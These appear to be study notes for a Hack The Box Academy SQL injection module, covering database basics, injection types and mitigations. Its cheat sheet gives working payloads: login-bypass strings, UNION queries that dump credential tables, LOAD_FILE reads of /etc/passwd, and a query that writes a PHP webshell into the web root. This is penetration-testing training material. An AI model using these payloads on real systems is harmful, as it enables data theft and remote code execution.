---
title: "SQL Injection Fundamentals"
description: "CPTS field notes for HTB Academy module 17, SQL Injection Fundamentals: condensed concepts, exact commands and a cheat sheet."
---

## Overview
Core manual SQL injection module, built bottom-up: database/DBMS theory (relational vs NoSQL), practical MySQL CLI/syntax (CRUD, operators, precedence), then SQLi itself: how injection breaks a query's intended bounds, the full SQLi taxonomy (in-band/blind/out-of-band), authentication-bypass payloads (OR injection, comments), UNION-based injection (column-count discovery, data extraction), database/table/column enumeration via `INFORMATION_SCHEMA`, privilege checking, and file read/write through SQLi (leading to webshell upload when the DB user has file privileges); then closes with real mitigation techniques (sanitization, validation, least privilege, WAF, parameterized queries). The skills assessment adds Burp Suite HTTPS-interception setup as a black-box SQLi testing precondition.

## Key Concepts
- **DBMS fundamentals**: a DBMS creates/defines/hosts/manages databases; key features are concurrency, consistency, security (user auth/permissions), reliability (backup/rollback), and SQL itself as the query interface. Typical two-tier architecture: Tier I (client-side app) passes requests to Tier II (DBMS), which executes and returns data/errors.
- **Relational vs non-relational databases**: relational DBs (MySQL, PostgreSQL, SQL Server, Oracle) use a schema: tables/rows/columns linked via keys (an RDBMS links tables via shared key columns, e.g. `users.id` ↔ `posts.user_id`); the relationship between tables is itself called the Schema. Non-relational/NoSQL DBs (MongoDB) skip tables/schemas entirely, using Key-Value, Document-Based, Wide-Column, or Graph storage models instead; far more flexible/scalable for loosely-structured data, but injected differently (NoSQL injection, a separate attack class covered elsewhere).
- **SQL injection root cause**: untrusted input concatenated directly into a SQL query string instead of being sanitized/parameterized: e.g. `$query = "select * from logins where username like '%$searchInput'";` lets an attacker append a single quote (`'`) to escape the intended string literal and inject real SQL. Classic discovery payloads to test a parameter: `'`, `"`, `#`, `;`, `)` (URL-encoded: `%27`, `%22`, `%23`, `%3B`, `%29`).
- **Syntax-error constraint**: breaking out with one quote often causes a SQL syntax error unless the rest of the query is neutralized: either comment out everything after the injection point, or craft the payload so the total quote count stays even/balanced so the query remains syntactically valid.
- **SQLi taxonomy** (by how output is retrieved):
  - *In-band*: output appears directly on the page. Two subtypes: **Union-based** (use `UNION SELECT` to append data into the existing output) and **Error-based** (intentionally trigger a SQL/PHP error that leaks query output in the error message).
  - *Blind*: no output printed directly; must infer data via SQL logic. **Boolean-based** (a conditional statement changes whether the page returns its normal output at all) and **Time-based** (a conditional `SLEEP()` delays the response if true); both extract data character-by-character.
  - *Out-of-band*: no direct or inferable channel; data is exfiltrated to an attacker-controlled external channel (e.g. a DNS lookup) and retrieved from there.
  - This module focuses specifically on **Union-based** in-band SQLi.
- **Authentication bypass**: classic `' or '1'='1` style payloads exploit a login query that concatenates user input directly (e.g. `... WHERE user='$u' AND pass='$p'`). Because MySQL operator precedence evaluates `AND` before `OR`, injecting `admin' or '1'='1` makes the WHERE clause evaluate `(username='admin' OR '1'='1') ` as true regardless of password: or more simply `something' or '1'='1` in either field achieves the same without needing a known username.
- **Comments to neutralize the rest of a query**: MySQL supports `--` (needs a trailing space, `-- `, often written `-- -` or URL-encoded `--+` to preserve the space) and `#` (URL-encoded `%23`, since `#` is treated as a URL fragment by browsers) as line comments, plus `/**/` inline (rarely used in basic SQLi). `admin'--` comments out the password check entirely; when the real query wraps conditions in parentheses (e.g. `(username='admin')`), an unbalanced-parenthesis syntax error means you need `admin')-- ` to close and comment correctly.
- **UNION-based injection mechanics**: `UNION SELECT` lets you append a second query's results to the original query's output: requires (a) the same number of columns, and (b) compatible data types per column (numbers/strings must line up; `NULL` is a handy universal filler that fits any data type). Where a required column isn't needed for actual data, pad it with junk (a number, or `NULL`); and numbers conveniently double as position-trackers to find which columns are reflected to the page.
- **Column-count discovery** (two interchangeable methods):
  - *`ORDER BY` trick*: increment `ORDER BY N-- -` until the query errors or output stops; the last successful N is the column count (keeps returning normal result until failure).
  - *Trial UNION*: try `UNION SELECT 1,2,3-- -`, increasing the count until the "different number of columns" error disappears (reverse pattern: errors until success).
- **Finding the injection point (which column is reflected)**: not every selected column is printed on the page (e.g. an `id` column is often used internally but never shown): test by replacing a junk number with `@@version` (or another real SQL function) to confirm both that you have genuine query execution AND which column position is safe to place real payloads in.
- **`INFORMATION_SCHEMA`**: MySQL's built-in metadata database: queried with the dot operator (`database.table`) since it isn't in the current DB's own namespace. `SCHEMATA` lists all databases (`SCHEMA_NAME` column, ignore default `mysql`/`information_schema`/`performance_schema`/`sys`), `TABLES` lists tables (`TABLE_NAME`/`TABLE_SCHEMA`, filterable by `table_schema`), `COLUMNS` lists columns (`COLUMN_NAME`/`TABLE_NAME`/`TABLE_SCHEMA`, filterable by `table_name`); the standard chain from "I have injection" to "I know the whole DB structure" without any prior knowledge of table/column names, then dump real data with `database.table` syntax across database boundaries.
- **MySQL operator precedence** (for building correct boolean payloads): `*`/`/`/`%` -> `+`/`-` -> comparison (`=`,`<`,`>`,`LIKE`, etc.) -> `NOT`/`!` -> `AND`/`&&` -> `OR`/`||`: getting this wrong silently breaks a crafted payload's logic. In MySQL, any non-zero value is "true" (usually shown as `1`); `0` is false.
- **DBMS fingerprinting**: guess from the web stack (Apache/Nginx -> likely MySQL on Linux; IIS -> likely MSSQL) but confirm with test payloads: `SELECT @@version` (full output, e.g. returns `10.3.22-MariaDB-1ubuntu1`, identifying MariaDB), `SELECT POW(1,1)` (numeric-only output contexts), `SELECT SLEEP(5)` (blind/no-output, confirms injection via a 5-second delay with no visible result, a time-based blind technique).
- **Privilege enumeration matters**: before attempting file read/write, confirm the current DB user (`user()`, `current_user()`, or `mysql.user`), whether they're a superuser (`super_priv` column in `mysql.user`), and their full grants (`information_schema.user_privileges`, filterable by `grantee`): a low-priv account can't `LOAD_FILE`/`OUTFILE` regardless of injection success, even if `root` happens to be the DB user.
- **File read/write via SQLi**: `LOAD_FILE('/path')` reads arbitrary local files (if the `FILE` privilege is granted AND the OS user running MySQL can read the file): can leak `/etc/passwd`, or even leak PHP source code (though browsers render the HTML output, so `Ctrl+U`/view-source is needed to see the actual PHP). Writing requires three things: `FILE` privilege, the `secure_file_priv` global variable not blocking the target path, and OS write access to the target directory. `secure_file_priv` semantics: empty string = read/write anywhere (MariaDB's default); a set path = restricted to that directory only (MySQL's stock default is `/var/lib/mysql-files`, meaning out-of-the-box MySQL blocks arbitrary file I/O); `NULL` = file I/O disabled entirely. Check it via `information_schema.global_variables` (`variable_name`/`variable_value`, filtered to `secure_file_priv`) since `SHOW VARIABLES` isn't directly usable inside a UNION injection.
- **`SELECT ... INTO OUTFILE`**: writes query/string output to a file (e.g. `SELECT 'test' INTO OUTFILE '/tmp/test.txt'`): the created file is owned by the DB server's OS user (commonly `mysql`). Writing a PHP webshell (`<?php system($_REQUEST[0]); ?>`) directly into the discovered/guessed web root is a direct SQLi->RCE escalation when permissions allow it; finding the webroot can involve `LOAD_FILE`-reading server configs (Apache's `/etc/apache2/apache2.conf`, Nginx's `/etc/nginx/nginx.conf`, IIS's `ApplicationHost.config`), fuzzing common webroot paths, or inferring it from displayed server errors.
- **Mitigation techniques** (all demonstrated against the module's own PHP examples): (1) **input sanitization** via escaping functions (`mysqli_real_escape_string()` for MySQL, `pg_escape_string()` for PostgreSQL) neutralize quote characters; (2) **input validation** restricts input to an expected pattern via regex (`preg_match()` with something like `/^[A-Za-z\s]+$/` for a port-code field) and rejects anything else outright; (3) **least-privilege DB users**: create dedicated low-priv accounts (`CREATE USER ...; GRANT SELECT ON db.table TO user IDENTIFIED BY ...;`) scoped to exactly what the web app needs, never superuser/admin accounts for app-facing queries; (4) **Web Application Firewalls** (ModSecurity, Cloudflare) pattern-match and reject malicious-looking requests (e.g. anything containing `INFORMATION_SCHEMA`) as a defense-in-depth layer; (5) **parameterized queries / prepared statements** (`mysqli_prepare()` + `?` placeholders + `mysqli_stmt_bind_param()`) are the gold-standard fix; input is bound as data, never concatenated as code, so injection becomes structurally impossible regardless of content.

## Tools & Commands
Official module cheatsheet plus commands demonstrated across all sections:

### MySQL basics (manual interaction, for understanding/testing queries directly)

```
mysql -u root -h docker.hackthebox.eu -P 3306 -p
SHOW DATABASES
USE users
CREATE TABLE logins (id INT NOT NULL AUTO_INCREMENT, username VARCHAR(100) UNIQUE NOT NULL, password VARCHAR(100) NOT NULL, date_of_joining DATETIME DEFAULT NOW(), PRIMARY KEY (id))
SHOW TABLES
DESCRIBE logins
INSERT INTO table_name VALUES (value_1,..)
INSERT INTO table_name(column2, ...) VALUES (column2_value, ..)
UPDATE table_name SET column1=newvalue1, ... WHERE <condition>
SELECT * FROM table_name
SELECT column1, column2 FROM table_name
DROP TABLE logins
ALTER TABLE logins ADD newColumn INT
ALTER TABLE logins RENAME COLUMN newColumn TO oldColumn
ALTER TABLE logins MODIFY oldColumn DATE
ALTER TABLE logins DROP oldColumn
SELECT * FROM logins ORDER BY column_1
SELECT * FROM logins ORDER BY column_1 DESC
SELECT * FROM logins ORDER BY column_1 DESC, id ASC
SELECT * FROM logins LIMIT 2
SELECT * FROM logins LIMIT 1, 2                            # offset 1, then return 2 rows
SELECT * FROM table_name WHERE <condition>
SELECT * FROM logins WHERE username LIKE 'admin%'          # % = zero-or-more wildcard, _ = exactly one char
```

### MySQL operator precedence (highest to lowest)

```
# 1. Division (/), Multiplication (*), Modulus (%)
# 2. Addition (+), Subtraction (-)
# 3. Comparison (=, !=, <, >, <=, >=, LIKE)
# 4. NOT (!)
# 5. AND (&&)
# 6. OR (||)
```

### SQLi discovery payloads (and URL-encoded forms)

```
'   -> %27
"   -> %22
#   -> %23
;   -> %3B
)   -> %29
```

### Comments (to neutralize the rest of the original query)

```
-- -        # -- needs a trailing space; written with an extra dash to show it, or URL-encoded as --+
#           # URL-encode as %23 since browsers treat raw # as a URL fragment
```

### Auth Bypass

```
admin' or '1'='1
' or '1'='1
admin'-- -
admin')-- -                                                 # when the real query wraps conditions in parentheses
```

### UNION clause basics

```
SELECT * FROM ports UNION SELECT * FROM ships               # combine results from two SELECTs; requires equal column count + compatible types
```

### UNION Injection -- column count discovery

```
' order by 1-- -                                            # increment until it errors; last success = column count
cn' UNION select 1,2,3-- -                                   # trial UNION with placeholder column count; increment until it succeeds
```

### UNION Injection -- confirm injection + find reflected column

```
cn' UNION select 1,@@version,3,4-- -                         # place a real function in place of a junk number to confirm + locate reflected column
UNION select username, 2, 3, 4 from passwords-- -            # extract real data into a reflected column
```

### DB Enumeration (fingerprinting)

```
SELECT @@version                                            # fingerprint MySQL (query output visible) -- e.g. 10.3.22-MariaDB-1ubuntu1
SELECT POW(1,1)                                              # fingerprint MySQL (numeric-only output contexts)
SELECT SLEEP(5)                                              # fingerprint MySQL (blind, no output -- time-based)
```

### DB Enumeration (via INFORMATION_SCHEMA)

```
cn' UNION select 1,database(),2,3-- -                                                                      # current database name
cn' UNION select 1,schema_name,3,4 from INFORMATION_SCHEMA.SCHEMATA-- -                                      # list all databases
cn' UNION select 1,TABLE_NAME,TABLE_SCHEMA,4 from INFORMATION_SCHEMA.TABLES where table_schema='dev'-- -      # list tables in a database
cn' UNION select 1,COLUMN_NAME,TABLE_NAME,TABLE_SCHEMA from INFORMATION_SCHEMA.COLUMNS where table_name='credentials'-- -   # list columns in a table
cn' UNION select 1, username, password, 4 from dev.credentials-- -                                           # dump data from a table in ANOTHER database (dot operator)
```

### Privileges

```
cn' UNION SELECT 1, user(), 3, 4-- -                                                                          # find current DB user
cn' UNION SELECT 1, super_priv, 3, 4 FROM mysql.user WHERE user="root"-- -                                    # check for admin/superuser privileges
cn' UNION SELECT 1, grantee, privilege_type, is_grantable FROM information_schema.user_privileges WHERE grantee="'root'@'localhost'"-- -   # list all user privileges
cn' UNION SELECT 1, variable_name, variable_value, 4 FROM information_schema.global_variables where variable_name="secure_file_priv"-- -    # check secure_file_priv before attempting file I/O
```

### File Injection (requires FILE privilege + secure_file_priv allowing it)

```
cn' UNION SELECT 1, LOAD_FILE("/etc/passwd"), 3, 4-- -                                                        # read a local file
cn' UNION SELECT 1, LOAD_FILE("/var/www/html/search.php"), 3, 4-- -                                           # leak PHP source (view with Ctrl+U / view-source, browser renders HTML otherwise)
SELECT * from users INTO OUTFILE '/tmp/credentials'                                                           # export query results to a file
select 'file written successfully!' into outfile '/var/www/html/proof.txt'                                     # write a string to a local file (webroot test)
cn' union select "",'<?php system($_REQUEST[0]); ?>', "", "" into outfile '/var/www/html/shell.php'-- -        # write a webshell into the web root -> RCE
# trigger: http://SERVER_IP:PORT/shell.php?0=id
```

### Mitigation (defender-side code patterns)

```
mysqli_real_escape_string($conn, $_POST['username'])                      # escape quotes before use in a query
pg_escape_string(...)                                                       # PostgreSQL equivalent
preg_match("/^[A-Za-z\s]+$/", $input)                                       # input validation -- reject anything not matching an expected pattern
CREATE USER 'reader'@'localhost'; GRANT SELECT ON ilfreight.ports TO 'reader'@'localhost' IDENTIFIED BY 'p@ssw0Rd!!';   # least-privilege DB account for the web app
mysqli_prepare($conn, "SELECT * FROM logins WHERE username=? AND password=?"); mysqli_stmt_bind_param($stmt, 'ss', $username, $password);   # parameterized query / prepared statement
```

## Enumeration
`INFORMATION_SCHEMA` queries (SCHEMATA -> TABLES -> COLUMNS) are themselves the enumeration path once any injection point is confirmed: no prior knowledge of the schema is needed. Before that, confirm the DBMS type (`@@version`, `POW(1,1)`, or `SLEEP(5)` for blind cases) and the exact column count/reflected position (`ORDER BY` or trial `UNION`).

## Exploitation / Technique Walkthrough
1. Find an injectable parameter (single quote `'` breaks the query / causes an error or behavior change; test the other discovery payloads `"`, `#`, `;`, `)` too).
2. Determine column count (`ORDER BY` incrementing until error, or trial `UNION SELECT 1,2,3...` incrementing until success).
3. Confirm which columns reflect into visible output by substituting a real function (`@@version`) for a junk number.
4. Fingerprint the DB (`@@version`/`POW(1,1)`/`SLEEP(5)`) and enumerate schema via `INFORMATION_SCHEMA` (SCHEMATA -> TABLES -> COLUMNS).
5. Extract target data (credentials, etc.) via UNION SELECT from the identified tables/columns, using `database.table` syntax to cross database boundaries.
6. Check current user and privileges (`user()`, `super_priv`, `information_schema.user_privileges`) before attempting file operations.
7. If privileges allow, check `secure_file_priv`, then escalate to file read (`LOAD_FILE`) or file write (`INTO OUTFILE`): locate/guess the webroot and write a PHP webshell for full RCE.

## Privilege Escalation Notes
File write via `INTO OUTFILE` dropping a webshell in the web root is the direct SQLi->RCE path covered here; see **SQLMap Essentials** (18) for automating this whole flow and **Linux/Windows Privilege Escalation** (25/26) for what comes after landing a shell.

## Cheat Sheet / Quick Reference
- `' or '1'='1` / `admin'-- ` / `admin')-- -` are the first auth-bypass payloads to try (the last for parenthesis-wrapped queries).
- `ORDER BY` incrementing (errors until failure) or trial `UNION SELECT` (errors until success) are the two interchangeable ways to find column count before attempting a real UNION payload.
- Use a real function (`@@version`) in place of a junk number to both confirm genuine execution and find which column is actually printed to the page.
- `INFORMATION_SCHEMA.SCHEMATA` -> `.TABLES` -> `.COLUMNS` is the standard blind-enumeration chain; use `database.table` dot-syntax to read across database boundaries.
- `LOAD_FILE()` / `INTO OUTFILE` both require the `FILE` privilege AND a permissive `secure_file_priv` setting (empty = anywhere, a path = restricted, `NULL` = disabled): check `information_schema.global_variables` before assuming file ops will work.
- `--` comments need a trailing space (write/encode as `-- -` or `--+`); `#` needs URL-encoding (`%23`) when placed directly in a URL, since browsers treat a raw `#` as a fragment.
- The real, durable fix is parameterized queries/prepared statements: sanitization and validation are useful layers but are easy to get wrong or bypass.

## Related HTB Machines / Labs
- Module's own Skills Assessment: black-box SQLi pentest against `chattr GmbH`'s web app, including setting up Burp Suite to intercept HTTPS traffic first (via Burp's integrated Chromium browser, or installing Burp's CA cert + FoxyProxy in Firefox) before testing for and exploiting SQLi.

## Gotchas & Lessons Learned
- A UNION injection with the wrong column count just errors out: always confirm count first rather than guessing blindly with real payloads.
- Column data types must be compatible across the UNION: if a numeric column is used to reflect a long string, pad/dummy the others appropriately (or just use `NULL`, which fits any type).
- `secure_file_priv` is restrictive by default on stock MySQL (`/var/lib/mysql-files` only) and can be `NULL` (fully disabled) on hardened configs: silently blocks `LOAD_FILE`/`OUTFILE` even with `FILE` privilege; always check its value first via `information_schema.global_variables`.
- Reading a PHP file via `LOAD_FILE` often renders as executed HTML in the browser rather than showing source: use view-source/`Ctrl+U` to see the actual PHP code.
- MySQL does not support stacked queries (`query1; query2;`) the way MSSQL/PostgreSQL do: don't rely on a semicolon-separated second query against a MySQL backend.
- Testing HTTPS targets requires Burp's CA trusted in the browser (or using Burp's own integrated browser) before interception will work at all: an easy setup step to forget before a web-app assessment.
